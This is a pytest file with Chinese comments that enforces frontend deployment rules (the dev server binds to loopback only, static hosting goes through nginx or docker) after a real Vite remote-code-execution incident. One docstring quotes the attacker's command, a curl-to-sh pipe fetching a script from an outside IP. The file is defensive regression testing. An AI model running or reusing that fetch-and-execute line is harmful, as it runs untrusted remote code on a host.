"""前端启动形态契约 —— dev 只绑回环 / static 走构建产物 / 静态服务收尾。

背景（真实事故）：线上把 Vite dev server 以 0.0.0.0 对外提供前端，
被打 GHSA-p4f5-76q4-ffq7（`__vite-browser-external:` 模块 id 未转义 →
`import.meta.glob` 的服务端 eval → 任意命令执行）。日志里能看到攻击者
`execSync("ls -la ...")` 的真实输出，属已执行事件而非单纯报错。

因此把"对外提供前端"与"本地开发"结构性拆开：
- `FRONTEND_MODE=dev`    → dev server，缺省只绑 127.0.0.1（本机开发）
- `FRONTEND_MODE=static` → `npm run build` + 静态服务器（生产/服务器部署唯一形态）

本文件锁住口径，防止后续改动把 0.0.0.0 的 dev server 重新放回生产链路。
"""

import os
import re
import subprocess
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
FRONTEND_PORT_SH = ROOT / "backend" / "scripts" / "frontend_port.sh"
START_ALL = ROOT / "start-all.sh"
STOP_ALL = ROOT / "stop-all.sh"
KILL_PORTS = ROOT / "kill-ports.sh"
VITE_CONFIG = ROOT / "frontend" / "vite.config.ts"
ENV_EXAMPLE = ROOT / ".env.example"


def _resolve_env(extra: dict | None = None) -> dict:
    """按 frontend_port.sh 的唯一口径解析，返回各键实际生效值。

    先剥掉调用方可能残留的同名环境变量（本机 shell 里 set 过会让断言假绿）。
    """
    env = {k: v for k, v in os.environ.items()
           if k not in {"FRONTEND_PORT", "FRONTEND_MODE", "FRONTEND_HOST",
                        "FRONTEND_STATIC_SERVER", "FRONTEND_DOCKER_CONTAINER",
                        "FRONTEND_DOCKER_IMAGE"}}
    env.update(extra or {})
    out = subprocess.run(["bash", str(FRONTEND_PORT_SH), "--env"],
                         capture_output=True, text=True, check=True, env=env)
    return dict(line.split("=", 1) for line in out.stdout.strip().splitlines())


def test_dev_mode_defaults_to_loopback_only():
    """dev server 缺省必须只绑回环：这是消除攻击面的第一道结构约束。"""
    resolved = _resolve_env({"FRONTEND_MODE": "dev"})
    assert resolved["FRONTEND_HOST"] == "127.0.0.1", (
        "dev 模式缺省绑定不是回环：dev server 一旦网络可达就是被利用的那个配置")


def test_static_mode_defaults_to_all_interfaces():
    """static 模式托管的是静态产物（无服务端执行面），缺省允许对外。"""
    resolved = _resolve_env({"FRONTEND_MODE": "static"})
    assert resolved["FRONTEND_HOST"] == "0.0.0.0"
    assert resolved["FRONTEND_STATIC_SERVER"] == "nginx"


def test_invalid_mode_fails_loud():
    """非法 FRONTEND_MODE 必须直接失败，不得静默回退到 dev/static 之一。"""
    proc = subprocess.run(["bash", str(FRONTEND_PORT_SH), "--env"],
                          capture_output=True, text=True,
                          env={**os.environ, "FRONTEND_MODE": "prod"})
    assert proc.returncode != 0
    assert "FRONTEND_MODE" in proc.stderr and "static" in proc.stderr


def test_vite_dev_server_never_hardcodes_all_interfaces():
    """vite 配置不得再写死 host: '0.0.0.0'；必须从 FRONTEND_HOST 取、缺省回环。"""
    vite = VITE_CONFIG.read_text(encoding="utf-8")
    assert not re.search(r"host:\s*'0\.0\.0\.0'", vite), \
        "vite.config.ts 又把 dev server 写死到 0.0.0.0"
    assert re.search(r"const host = env\.FRONTEND_HOST \|\| '127\.0\.0\.1'", vite), \
        "vite 未从 FRONTEND_HOST 取绑定地址（缺省 127.0.0.1）"
    # preview 只服务构建产物，但同样需要自己的 proxy（preview 不继承 server.proxy）
    assert re.search(r"preview:\s*\{[^}]*proxy:\s*createProxyConfig\(\)", vite, re.S), \
        "preview 缺 proxy：静态产物下 /api 会全部 404"
    # 文件访问边界必须显式 deny 环境变量（Vite 历史 CVE 的常见后果是读 .env）
    assert re.search(r"fs:\s*\{[^}]*deny:\s*\[[^\]]*'\.env'", vite, re.S), \
        "vite server.fs.deny 丢失 .env 边界"


def test_start_script_has_both_launch_modes():
    """start-all.sh 必须按模式分派：dev 传 --host，static 先构建再静态托管。"""
    script = START_ALL.read_text(encoding="utf-8")
    assert 'if [ "$FRONTEND_MODE" = "static" ]' in script, "缺少 static 模式分派"
    # dev 分支：绑定地址必须显式传给 vite（否则 CLI 缺省会退回 0.0.0.0 口径外的行为）
    assert re.search(r'npm run dev -- --host "\$FRONTEND_HOST" --port "\$FRONTEND_PORT"', script), \
        "dev 启动未把 FRONTEND_HOST 传给 vite"
    # static 分支：必须先确保产物与当前源码一致（命中预构建包则免编译，未命中按
    # FRONTEND_DIST_SOURCE 决定回落编译还是失败）——不变式仍是“不得直接拿旧 dist 顶上”
    assert re.search(r"start_frontend_static\(\)\s*\{[^}]*ensure_frontend_dist\s*\|\|\s*return 1", script, re.S), \
        "static 入口未先确保产物与源码一致"
    assert 'source "$PROJECT_ROOT/backend/scripts/frontend_dist.sh"' in script, \
        "未接入预构建包解析：FRONTEND_DIST_SOURCE 会静默失效"
    assert script.count("ensure_frontend_dist") >= 2, \
        "前台 static 分支漏接预构建包（只有后台分支生效会让两种模式行为不同）"
    # 没有 nginx 时必须 fail-loud 并给出可操作选项，不得静默改用 dev server
    assert "但本机没有 nginx" in script
    assert "FRONTEND_STATIC_SERVER=preview" in script, "缺 preview 这一显式临时选项的指引"


def test_dev_mode_public_bind_is_refused_not_just_warned():
    """dev 模式绑非回环地址必须**拒绝启动**，不能只打一条告警。

    真实事故（2026-12-01）：线上 dev server（:5173）在网络可达，被利用执行
    `/bin/sh -c "curl http%3A/185.190.56.193/vite1201.js | sh"`。告警文案早就写在
    这里，但“告警后继续起”等于把 RCE 面保留下来——所以口径必须是 fail-loud。
    """
    script = START_ALL.read_text(encoding="utf-8")
    m = re.search(
        r'if \[ "\$FRONTEND_HOST" != "127\.0\.0\.1" \] && \[ "\$FRONTEND_HOST" != "localhost" \]; then'
        r'[\s\S]{0,700}?return 1',
        script,
    )
    assert m, "dev 绑定非回环地址仍只是告警：线上就是在这条路径上被打穿"
    guard = m.group(0)
    assert "ADH_ALLOW_DEV_EXPOSURE" in guard, \
        "拒绝后无显式放行开关：本机联调会彻底没有出路（只能改脚本，等于没有护栏）"
    assert "FRONTEND_MODE=static" in guard, "拒绝文案未给出服务器部署的正确形态"

    env = ENV_EXAMPLE.read_text(encoding="utf-8")
    assert "ADH_ALLOW_DEV_EXPOSURE" in env, \
        ".env.example 未说明该逃生开关，后人只会删掉护栏"


def test_static_nginx_config_contract():
    """生成的 nginx 配置必须覆盖 API 反代 / SPA 回退 / index.html 不缓存。"""
    script = START_ALL.read_text(encoding="utf-8")
    conf = script.split("<<'NGINX_CONF'", 1)[1].split("NGINX_CONF\n", 1)[0]
    assert "proxy_pass http://127.0.0.1:__BACKEND_PORT__" in conf, "缺 /api 后端反代"
    assert "try_files $uri $uri/ /index.html" in conf, "缺 SPA 回退"
    assert 'add_header Cache-Control "no-cache"' in conf, \
        "index.html 未禁缓存：发版后浏览器会拿旧清单白屏"
    assert "client_body_temp_path __FRONTEND_NGINX_DIR__/temp" in conf, \
        "临时目录未落在项目内：非 root 运行会因无权写 /var/lib/nginx 起不来"


def test_stop_and_kill_scripts_target_nginx_master():
    """按端口杀只会杀到 worker（master 会立刻重启）：必须按配置锚定 master。"""
    stop = STOP_ALL.read_text(encoding="utf-8")
    kill = KILL_PORTS.read_text(encoding="utf-8")
    for name, text in (("stop-all.sh", stop), ("kill-ports.sh", kill)):
        assert "nginx: master process nginx -c" in text, f"{name} 未按配置锚定 nginx master"
        assert "runtime/nginx" in text or "FRONTEND_NGINX" in text, \
            f"{name} 未指向项目自管的 nginx 运行目录"


def test_env_example_documents_the_mode_switch():
    """配置模板必须写清两种形态：否则部署者只会看到 FRONTEND_PORT 一个键。"""
    text = ENV_EXAMPLE.read_text(encoding="utf-8")
    assert "FRONTEND_MODE" in text and "static" in text
    assert "GHSA-p4f5-76q4-ffq7" in text, "缺漏洞出处，后人会再次把 dev server 放出去"


# ═══════════════════════════════════════════════════════════════════
# FRONTEND_STATIC_SERVER=docker（本地镜像托管，宿主机不装 nginx）
# ═══════════════════════════════════════════════════════════════════

def test_docker_server_is_a_resolved_static_implementation():
    """docker 必须是合法取值，容器名/镜像同源解析（stop/kill 不能各写一个名字）。"""
    resolved = _resolve_env({"FRONTEND_MODE": "static",
                             "FRONTEND_STATIC_SERVER": "docker"})
    assert resolved["FRONTEND_STATIC_SERVER"] == "docker"
    assert resolved["FRONTEND_DOCKER_CONTAINER"] == "adh-frontend"
    assert resolved["FRONTEND_DOCKER_IMAGE"] == "nginx:1.27-alpine"

    proc = subprocess.run(["bash", str(FRONTEND_PORT_SH), "--env"],
                          capture_output=True, text=True,
                          env={**os.environ, "FRONTEND_STATIC_SERVER": "pm2"})
    assert proc.returncode != 0
    assert "docker" in proc.stderr, "非法取值的提示未列出 docker，部署者发现不了这条路"


def test_start_script_docker_branch_contracts():
    """docker 分支：先构建 → run → 探活 → 失败删容器；不得静默降级到别的实现。"""
    script = START_ALL.read_text(encoding="utf-8")

    assert re.search(r'docker\)\s+start_frontend_docker', script), \
        "static 入口未分派 docker 实现"
    assert re.search(r"start_frontend_docker\(\)\s*\{[\s\S]{0,3000}--network host", script), \
        "docker 未用 host 网络：容器内 127.0.0.1 指向自己，/api 会全 502"
    assert '-v "$FRONTEND_DIST:/usr/share/nginx/html:ro,z"' in script, \
        "未挂载构建产物（容器只托管不构建）"
    assert '-v "$FRONTEND_DOCKER_CONF:/etc/nginx/conf.d/default.conf:ro,z"' in script, \
        "未挂载派生配置；:z 缺失时 CentOS SELinux 会 403"
    assert 'docker image inspect "$FRONTEND_DOCKER_IMAGE"' in script, \
        "未在起容器前校验镜像（缺失必须显式失败，不自动 pull 也不静默换实现）"
    # 探活失败必须回滚，不能留下 running 但 502 的容器；回滚同样按统一收口（删后核验）
    assert re.search(r"探活失败[^\n]*\n(?:[^\n]*\n){0,4}\s*if ! remove_frontend_container", script), \
        "docker 探活失败后未删除容器（留半态）或自己拼了 docker rm"
    # 容器是常驻服务：前台模式必须显式拒绝并指路后台模式
    assert "常驻容器，不支持前台模式" in script


def test_docker_conf_is_derived_from_single_source():
    """容器配置从 frontend/nginx.conf 派生，不得另写第三份 server 块。"""
    script = START_ALL.read_text(encoding="utf-8")
    assert 'local src="$FRONTEND_DIR/nginx.conf"' in script, \
        "docker 配置未从 frontend/nginx.conf 派生（会与 compose 那份漂移）"
    assert 's|^[[:space:]]*listen 80;|' in script, "listen 未参数化到 FRONTEND_PORT"
    assert 's|http://backend:8000|' in script, "上游未参数化（host 网络下必须指 127.0.0.1）"
    # 替换没命中必须失败：否则会拿监听 80 的配置起容器
    assert "listen 未按 FRONTEND_PORT=" in script
    assert "上游未替换为 127.0.0.1:" in script

    conf = (ROOT / "frontend" / "nginx.conf").read_text(encoding="utf-8")
    assert "client_max_body_size 200m;" in conf, \
        "缺上传上限（镜像默认 1m，大附件上传会 413）"
    assert re.search(r'location = /index\.html \{\s*add_header Cache-Control "no-cache";', conf, re.S), \
        "index.html 未禁缓存：发版后浏览器拿旧清单白屏"


def test_container_name_and_removal_are_single_sourced():
    """容器名只在 frontend_port.sh 解析；删除动作（含删后核验）也只在那里，stop/kill/start 复用。"""
    for path in (STOP_ALL, KILL_PORTS, START_ALL):
        text = path.read_text(encoding="utf-8")
        assert "adh-frontend" not in text, \
            f"{path.name} 又写死了一份容器名：口径只允许在 frontend_port.sh 解析"
        # 允许告警文案里写 `docker rm -f <name>`，但不得真的在本脚本拼删除命令
        assert not re.search(r'docker rm -f\s+"?\$', text), \
            f"{path.name} 自己拼了 docker rm：删除+核验应在 frontend_port.sh 一处（否则会再次出现静默跳过）"
        assert "remove_frontend_container" in text, \
            f"{path.name} 未复用统一的容器收口函数"

    port_sh = FRONTEND_PORT_SH.read_text(encoding="utf-8")
    assert 'docker rm -f "$t"' in port_sh, "删除动作未落在唯一口径文件"


def test_container_shutdown_discovers_by_port_and_fails_loud():
    """容器名对不上也必须收口，且删不掉时不得打印“已停止”（假成功）。

    历史缺陷：stop/kill 只用 `docker container inspect $FRONTEND_DOCKER_CONTAINER`，
    手工 docker run 起的别的名字或 compose 的 `<项目>-frontend-1` 一律 inspect 不到 →
    静默跳过 → 随后按端口 kill 主进程 → --restart 把容器拉回来 → 脚本说“已停止”而服务还在。
    """
    port_sh = FRONTEND_PORT_SH.read_text(encoding="utf-8")
    assert "find_container_by_listening_port()" in port_sh, \
        "缺按监听端口反查容器的函数（host 网络容器在 docker ps 里看不到端口）"
    assert "remove_frontend_container()" in port_sh, "缺统一的容器收口函数"
    assert "/proc/$pid/cgroup" in port_sh, \
        "未按 cgroup 归属识别容器进程（host 网络/端口映射两种形式只能靠这个）"
    assert "docker container inspect \"$t\"" in port_sh, \
        "删除后未核验容器真的不在了"

    stop = STOP_ALL.read_text(encoding="utf-8")
    assert "remove_frontend_container \"$FRONTEND_PORT\"" in stop, \
        "stop-all 未复用统一收口（名字对不上就会静默放过）"
    assert "docker_failed" in stop and "未真正停止" in stop, \
        "stop-all 未把容器删除失败传递到结论（删不掉仍会报“已停止”）"
    assert "find_container_by_listening_port" in stop, \
        "stop-all 未校验端口/容器归属：kill 后不核验就会把“被 --restart 拉起”误报成已停止"
    assert "部分服务未能停止" in stop and "exit 1" in stop, \
        "停不掉时未非零退出（调用方会当成成功）"

    kill = KILL_PORTS.read_text(encoding="utf-8")
    assert 'remove_frontend_container "$FRONTEND_PORT"' in kill, \
        "kill-ports 未复用统一收口"
    assert "前端容器未能删除" in kill, "kill-ports 删除失败未显式报错"

    start = START_ALL.read_text(encoding="utf-8")
    assert 'remove_frontend_container "$FRONTEND_PORT"' in start, \
        "start-all 起容器前未按端口收口残留（手工起的旧容器会继续占端口）"
    # 启动/停止两侧的收尾都只能转调唯一口径：自己写一份 remove 就会再出现“名字对不上就跳过”
    assert re.search(r"cleanup_frontend_docker\(\) \{\s*\n\s*remove_frontend_container \"\$FRONTEND_PORT\"", start), \
        "start-all 的 cleanup_frontend_docker 未转调统一收口"


def test_proxy_proto_is_forwarded_not_rewritten():
    """TLS 在外层终结时，代理只能**透传**外层协议，不得用自身 $scheme 覆盖。

    历史缺陷（线上）：项目 nginx/容器只监听 http :80，`X-Forwarded-Proto $scheme`
    恒为 http，把外层的 https 覆盖成 http → FastAPI「缺尾斜杠 → 301」生成
    `http://host/api/metrics/` 绝对 Location，浏览器按 Mixed Content 整条拦死
    （/api/metrics、/api/datasources、/api/admin/mcp-servers 全被 block）。
    正确形态：map 优先取 `$http_x_forwarded_proto`（外层传的 https），
    只有外层未传（纯 http 部署）才回落到自身 $scheme。
    """
    script = START_ALL.read_text(encoding="utf-8")
    template = script.split("<<'NGINX_CONF'", 1)[1].split("NGINX_CONF\n", 1)[0]
    container_conf = (ROOT / "frontend" / "nginx.conf").read_text(encoding="utf-8")

    for label, conf in (("start-all.sh 模板", template), ("frontend/nginx.conf", container_conf)):
        assert "map $http_x_forwarded_proto $adh_forwarded_proto" in conf, \
            f"{label} 缺协议透传 map（无法区分外层 https 与自身 http）"
        assert "proxy_set_header X-Forwarded-Proto $adh_forwarded_proto;" in conf, \
            f"{label} 未透传外层协议"
        assert "proxy_set_header X-Forwarded-Proto $scheme;" not in conf, \
            f"{label} 仍用 $scheme 覆盖：https 页面会拿到 http 跳转（Mixed Content）"
        assert 'default $http_x_forwarded_proto;' in conf and '""      $scheme;' in conf, \
            f"{label} 的 map 口径错：应优先外层值、空值才回落自身 scheme"
        assert "proxy_redirect ~^http://[^/]+(/.*)$ $1;" in conf, \
            f"{label} 缺相对路径归一：外层传不了协议时，301 仍会把 https 页面拽到 http"

    # map 是 http 层指令：模板里必须出现在 server 块之前，否则 nginx -t 直接失败
    assert template.index("map $http_x_forwarded_proto") < template.index("    server {"), \
        "start-all.sh 模板里的 map 落在了 server 块内/之后（nginx 语法错误）"
